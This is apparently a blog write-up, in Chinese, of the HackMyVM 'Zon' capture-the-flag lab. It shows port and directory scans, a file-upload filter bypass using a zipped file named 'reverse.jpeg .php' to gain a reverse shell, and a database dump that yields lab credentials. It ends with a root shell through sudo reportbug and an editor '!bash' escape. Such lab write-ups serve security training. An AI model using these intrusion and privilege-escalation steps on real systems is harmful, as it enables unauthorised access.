---
date: 2025-04-17T18:48:12+08:00
title : 'HackMyVM-Zon'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -p- 192.168.31.234 -o nmapscan/ports --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-17 06:47 EDT
Nmap scan report for zon (192.168.31.234)
Host is up (0.0040s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:95:8A:51 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 9.49 seconds

~ » gobuster dir -u http://192.168.31.234/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip,txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.31.234/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              Opera/8.50 (Windows ME; U; en)
[+] Extensions:              php,html,zip,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.php            (Status: 200) [Size: 29170]
/.php                 (Status: 403) [Size: 279]
/about.php            (Status: 200) [Size: 10538]
/contact.php          (Status: 200) [Size: 11753]
/blog.php             (Status: 200) [Size: 12490]
/.html                (Status: 403) [Size: 279]
/images               (Status: 301) [Size: 317] [--> http://192.168.31.234/images/]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.31.234/uploads/]
/upload.php           (Status: 500) [Size: 0]
/service.php          (Status: 200) [Size: 12239]
/report.php           (Status: 200) [Size: 13]
/icon                 (Status: 301) [Size: 315] [--> http://192.168.31.234/icon/]
/css                  (Status: 301) [Size: 314] [--> http://192.168.31.234/css/]
/js                   (Status: 301) [Size: 313] [--> http://192.168.31.234/js/]
/fonts                (Status: 301) [Size: 316] [--> http://192.168.31.234/fonts/]
/choose.php           (Status: 200) [Size: 1908]
/testimonial.php      (Status: 200) [Size: 17014]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/server-status        (Status: 403) [Size: 279]
Progress: 1102795 / 1102800 (100.00%)
===============================================================
Finished
===============================================================
```

有一个上传路径和上传点

![截图 1](assets/001.png)

经过尝试，这个地方只允许你上传只带有 .jpeg 文件的压缩包

做一个这样的 'reverse.jpeg .php' 文件

```text
~/workspace » zip 1.zip 'reverse.jpeg .php'
```

![截图 2](assets/002.png)

成功反弹!

```text
(remote) www-data@zon:/var/www/html/uploads$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
(remote) www-data@zon:/var/www/html/uploads$ cat .htaccess
# Désactiver l'exécution de PHP
<Files *.php>
deny from all
</Files>

(remote) www-data@zon:/var/www/html$ ls -la
total 152
drwxr-xr-x 8 www-data www-data  4096 Dec  3  2023 .
drwxr-xr-x 3 root     root      4096 Nov 25  2023 ..
-rw-r--r-- 1 www-data www-data 10538 Nov 30  2023 about.php
-rw-r--r-- 1 www-data www-data 12490 Nov 30  2023 blog.php
-rw-r--r-- 1 www-data www-data  1908 Nov 30  2023 choose.php
-rw-r--r-- 1 www-data www-data 11753 Nov 30  2023 contact.php
drwxr-xr-x 2 www-data www-data  4096 Nov 30  2023 css
drwxr-xr-x 2 www-data www-data  4096 Nov 30  2023 fonts
-rwxr-xr-x 1 www-data www-data   698 Nov 30  2023 hashDB.sh
drwxr-xr-x 2 www-data www-data  4096 Nov 30  2023 icon
drwxr-xr-x 2 www-data www-data  4096 Nov 30  2023 images
-rw-r--r-- 1 www-data www-data 29170 Nov 30  2023 index.php
drwxr-xr-x 3 www-data www-data  4096 Nov 30  2023 js
-rw-r--r-- 1 www-data www-data   291 Nov 30  2023 report.php
-rw-r--r-- 1 www-data www-data 12239 Nov 30  2023 service.php
-rw-r--r-- 1 www-data www-data 17014 Nov 30  2023 testimonial.php
-rw-r--r-- 1 www-data www-data  1421 Nov 30  2023 upload.php
drwxr-xr-x 2 www-data www-data  4096 Apr 17 13:21 uploads

(remote) www-data@zon:/var/www/html$ cat hashDB.sh
#!/bin/bash

# script that checks the database's integrity every minute

dump=/dev/shm/dump.sql
log=/var/log/db_integrity_check.log
true > "${log}"

/usr/bin/mysqldump -u admin -pudgrJbFc6Av#U3 admin credentials > "${dump}"
/usr/bin/sed -i '$d' "${dump}"

hash="29d8e6b76aab0254f7fe439a6a5d2fba64270dde087e6dfab57fa57f6749858a"
check_hash=$(sha256sum "${dump}" | awk '{print $1}')

if [[ "${hash}" != "${check_hash}" ]] ; then
  /usr/bin/wall "Alert ! Database hacked !"
  /usr/bin/du -sh /var/lib/mysql >> "${log}"
  /usr/bin/vmstat 1 3 >> "${log}"
else
  /usr/bin/sync && /usr/bin/echo 3 > /proc/sys/vm/drop_caches
  /usr/bin/echo "$(date) : Integrity check completed for ${dump}" >> "${log}"
fi

(remote) www-data@zon:/var/www/html$ mysql -u admin -p
Enter password: udgrJbFc6Av#U3
MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| admin              |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.006 sec)

MariaDB [(none)]> use admin
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [admin]> show tables;
+-----------------+
| Tables_in_admin |
+-----------------+
| credentials     |
+-----------------+
1 row in set (0.000 sec)

MariaDB [admin]> select * from credentials;
+----------+-------------------------+
| username | password                |
+----------+-------------------------+
| Freddie  | LDVK@dYiEa2I1lnjrEeoMif |
+----------+-------------------------+
1 row in set (0.000 sec)

(remote) www-data@zon:/var/www/html$ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/usr/bin/zsh
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
freddie:x:1000:1000:,,,:/home/freddie:/bin/zsh

~ » ssh freddie@192.168.31.234
freddie@192.168.31.234's password: LDVK@dYiEa2I1lnjrEeoMif
[oh-my-zsh] Would you like to update? [Y/n] n
[oh-my-zsh] You can update manually by running `omz update`
╭─freddie@zon ~
╰─$ id
uid=1000(freddie) gid=1000(freddie) groups=1000(freddie),100(users)

╭─freddie@zon ~
╰─$ cat user.txt
a0b4603c7fde7e4113d2ee5fbee5a038

╭─freddie@zon ~
╰─$ sudo -l
Matching Defaults entries for freddie on zon:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User freddie may run the following commands on zon:
    (ALL : ALL) NOPASSWD: /usr/bin/reportbug
╭─freddie@zon ~
╰─$ file /usr/bin/reportbug
/usr/bin/reportbug: Python script, ASCII text executable

╭─freddie@zon ~
╰─$ ls -la /usr/bin/reportbug
-rwxr-xr-x 1 root root 112750 Apr 29  2023 /usr/bin/reportbug

╭─freddie@zon ~
╰─$ sudo /usr/bin/reportbug
Running 'reportbug' as root is probably insecure! Continue [y|N|q|?]? y
Please enter the name of the package in which you have found a problem, or type 'other' to report a more general problem. If you don't know what package the bug is
in, please contact debian-user@lists.debian.org for assistance.
> vi
*** Welcome to reportbug.  Use ? for help at prompts. ***
Note: bug reports are publicly archived (including the email address of the submitter).
Detected character set: UTF-8
Please change your locale if this is incorrect.

Using 'root <ding@tom.com>' as your from address.
Getting status for vi...
No matching source or binary packages.
A package named "vi" does not appear to be installed; do you want to search for a similar-looking filename in an installed package [Y|n|q|?]?
Finding package for 'vi'...
Resolved as '/usr/bin/vim.tiny'.
Using package 'vim-tiny'.
A package named 'vi' does not appear to be installed on your system; however, 'vim-tiny' contains a file named '/usr/bin/vim.tiny'. Do you want to file your report
on the package reportbug found [Y|n|q|?]?
Getting status for vim-tiny...
Checking for newer versions at madison...

Your version (2:9.0.1378-2) of vim-tiny appears to be out of date.
The following newer release(s) are available in the Debian archive:
  stable: 2:9.0.1378-2+deb12u2
  testing: 2:9.1.1230-1
  unstable: 2:9.1.1230-1
Please try to verify if the bug you are about to report is already addressed by these releases.  Do you still want to file a report [y|N|q|?]? y
Will send report to Debian (per lsb_release).
Querying Debian BTS for reports on vim-tiny src:vim...
109 bug reports found:

Bugs with severity important
    1)  #813948  /usr/bin/vim.gtk: vim-gtk: spins with 100% CPU or segfaults if X11 logs out at E325 prompt
    2)  #888566  vim FTBFS on alpha: vim segfaults in the build
    3)  #888685  vim-gtk: segfaults after :set mouse=a in text console used for startx
    4)  #924389  vim-tutor: E484: Can't open file /usr/share/nvim/runtime/tutor/tutor.vim
    5) #1001586  vim-gtk3: GVim sometimes freezes when receiving focus due to switching workspaces on Gnome (Wayland)
    6) #1085065  vim: FTBFS: failing tests
(1-6/109) Is the bug you found listed above [y|N|b|m|r|q|s|f|e|?]?
 Bugs with severity normal: 8 remain
    7)  #173996  [vim-runtime] netrw dav method does not work
    8)  #264023  [vim] Numeric keypad keys not recognized when $TERM=screen
    9)  #305925  [vim-gtk] gvim window cannot be resized back under KDE
   10)  #347388  [vim-gtk] gvim --remote results in a raised window without focus
   11)  #375127  [vim] bufwinleave does not work across tabs
   12)  #379612  [vim-gtk] gvim handles restricted size incorrectly when tabs are displayed
   13)  #407364  [vim] Gujarati unicode characters not displayed
   14)  #413010  [vim-runtime] Netrw's sftp handler is more lenient in write than read
   15)  #413358  [vim] hangs in konsole with ERESTARTSYS and EAGAIN
   16)  #438477  [vim-runtime] syntax/mail.vim: incorrect parsing of mailEmail match group
   17)  #445238  [vim] write errors in swap file when on remote filesystem
   18)  #493776  vim: c++ indent can't handle constructor initializer list syntax
   19)  #501441  tex: wrong reformatting of lines which contain a comment
   20)  #507627  vim: makefile syntax breaks on nonascii filenames
   21)  #513430  Note that -x requires build-time support in man pages
   22)  #537632  vim-gtk: receive clipboard INCR transfer fails
   23)  #542430  [vim] vim try to expand files or directories that contain ~ (when using tcsh shell)
   24)  #563889  Vim: Bugs in apache syntax highlighting
   25)  #622650  foldmethod=syntax may cause drastic performance problems
   26)  #624804  syntax/pyrex.vim: incorrectly highlights identifiers containing "from"
   27)  #647325  Spell files include misspelling "interpretor"
   28)  #673702  Syntax highlighting for muttrc files gets confused by ^ in regexes
   29)  #698824  vim thinks a write-only file to be read-only
   30)  #700753  vim-runtime: syntax/exim.vim is outdated
   31)  #705007  E763: Word characters differ between spell files
   32)  #722117  vim: displays badly by default the special chars
   33)  #732388  vim-gnome: getbufvar(NR, '') vs. getbufvar(bufname(NR), '')
   34)  #744110  vim-gtk: gvim netrw does not correctly ask for password
   35)  #746491  vim: Ctrl+PgUp (and Down) does not switch beteen tabs
   36)  #752490  Please update /usr/share/vim/addons/doc/tags via dpkg trigger
   37)  #797640  vim: custom highlighting broken with upgrade to 2:7.4.826-1
   38)  #820628  Menu item just opens terminal
   39)  #833006  vim-gtk: ICE default IO error handler doing an exit(), pid = 2766, errno = 2 (ENOENT)
   40)  #845778  vim: Speed regression in compl-dictionary when running without GUI.
   41)  #863910  haskell highlighting colors lines starting with # operator in red
   42)  #881624  vim: Random crashes due to some memory corruption
   43)  #898933  vim empties file on full filesystem
(7-43/109) Is the bug you found listed above [y|N|b|m|r|q|s|f|e|?]?
Bugs with severity normal
   44)  #908066  vim uses an incorrect URL parser
   45)  #918454  vim should not Build-Depends: libtool-bin
   46)  #918521  vim FTCBFS: lots of reasons
   47)  #980302  dictionaries-common-dev: vim dictionary support
   48) #1028409  vim: insecure use of /var/tmp when editing .gz files
   49) #1051970  vim: clicking tab character selects next character after tab
   50) #1085844  E340: Internal error.  E438: u_undo: Line numbers wrong
   51) #1094959  vim-nox highlight visual cterm=reverse fails in trixie

Bugs with severity minor
   52)  #291415  [gvim] Default colorscheme loads prior to user-defined one causing "flash"
   53)  #412126  [vim-gtk] Wrong background color for tabs
   54)  #592496  vim-gtk: Status bar partly obscured
   55)  #597092  vim: syntax highlighting for anonymous C++ classes deriving from others
   56)  #648809  man page doesn't describe --remote-tab* command line options
   57)  #665048  pine.vim: adding new options
   58)  #669077  vim-runtime: yaml.vim syntax file misinterprets '#' within scalars as comments
   59)  #670466  vim: added FIXME XXX TODO keywords to html syntax file
   60)  #679741  syntax/catalog.vim: misinterprets "--" within other tokens as comment
   61)  #698789  vim-runtime: Make syntax does not highlight after blank lines and make conditionals
   62)  #781645  vim-common: man page swap filename description forgot the prepended "."
   63)  #796831  vim-runtime: syntax/sh.vim highlights "type="
   64)  #844107  Description to return to sane config unclear
   65)  #846264  vim: yacc/bison highlighting interprets semicolon in quotes as end of rule
   66)  #892178  vim: doesn't understand more than 1 nested list in the markdown highligter
   67)  #977141  vim: syntax highlight get this bit of bash wrong
   68)  #987060  vim: highlight: make: Incorrect highlighting in $(shell ...) expression
   69)  #989577  vim: highlight: Makefile: .SECONDEXPANSION: not correctly highlighted
   70) #1000023  vim: E315: ml_get: invalid lnum: 37 (or another number)
   71) #1040670  xxd.1: some remarks and editorial fixes for the manual
   72) #1074092  vim: Annoying visual bell in insert mode when pageing after upgrade to trixie
   73) #1077558  xxd.1: Some remarks and editorial changes for this man page
   74) #1094433  xxd.1: Some remarks and a patch with editorial changes for this man page
(44-74/109) Is the bug you found listed above [y|N|b|m|r|q|s|f|e|?]?
Bugs with severity wishlist
   75)  #137198  [vim] recognize more special keys
   76)  #178194  [vim] Provide better warning messages for recoding failures
   77)  #215677  [vim-runtime] Add support for C digraphs/trigraphs
   78)  #256743  [vim] global search flag to span linebreaks
   79)  #379107  [vim] Automatically determine terminal encoding from the environment
   80)  #419653  [vim-runtime] matchit plugin should jump to matching quotation mark when % is pressed
   81)  #421313  [vim-runtime] Handle xdvi config files with xdefaults mode
   82)  #460897  [vim-runtime] improve syntax-based folding of c/c++ comments
   83)  #475266  [vim-runtime] Add folding of mbox files
   84)  #488079  provide gvim alternative for all those non-bloated vim variants
   85)  #501572  Feature request: going back in s/foo/bar/c mode
   86)  #529087  vim: please implement a --drop-empty option
   87)  #539298  [vim] Use "latin1//TRANSLIT" when transcoding to latin1
   88)  #561318  console-based multiplayer vim
   89)  #595886  syntax/lhaskell.vim: please support autoindent of Bird-style .lhs
   90)  #598401  Command for deliberately discarding undo history
   91)  #704618  vim-runtime: Distinguish between python and python.django, setting filetype accordingly
   92)  #726591  vim-common: mailcap vim -R
   93)  #763556  syntax/robots.vim: Match "allow" directive in addition to "disallow"
   94)  #785646  please mention wildmenu in /etc/vim/vimrc
   95)  #795236  vim-runtime: String folding for python
   96)  #801480  Please automatically launch x-terminal-emulator if $DISPLAY but no tty
   97)  #842833  Please allow typical usage (here: pasting with gpm on console) in default config
   98)  #864865  support for vimrc.local.d
   99)  #885936  vim-runtime: please support TeX and YAML syntax highlighting within syntax/markdown.vim
  100)  #894536  vim: Name suggestions for edit command should not include directories
  101)  #911100  help: please cross-reference 'scrollbind' and 'cursorbind'
  102)  #911274  vim-nox: custom command completion should append space if -nargs=1 or -nargs=+
  103) #1001247  vim-doc: Please publish Vim packaging policy on the Web
  104) #1019257  vim: syntax highlight: roff, man: man highlighting could be improved with some roff rules
  105) #1027002  vim-runtime: please add syntax highlighting and indentation support for the Nim language

Resolved bugs with severity important
  106) #1099610  vim: CVE-2025-27423  [RESOLVED]
  107) #1101016  vim: CVE-2025-29768  [RESOLVED]
  108) #1102351  Cannot disable mouse support from /etc/vim/vimrc and /etc/vim/vimrc.tiny (in trixie)  [RESOLVED]
(75-108/109) Is the bug you found listed above [y|N|b|m|r|q|s|f|e|?]?
Resolved bugs with severity normal
  109) #1102333  Cannot Launch from Menu (Desktop file says Exec=vim but its really vim.tiny)   [RESOLVED]
(109-109/109) Is the bug you found listed above [y|N|b|m|r|q|s|f|e|?]?
Maintainer for vim-tiny is 'Debian Vim Maintainers <team+vim@tracker.debian.org>'.
Looking up dependencies of vim-tiny...
Getting changed configuration files...
```

一路进行下去可以看到进入了一个编辑器

直接 !bash 提权

```text
root@zon:~# cat root.txt
18a72aa09ce61fb487fd6745c8eba769
```
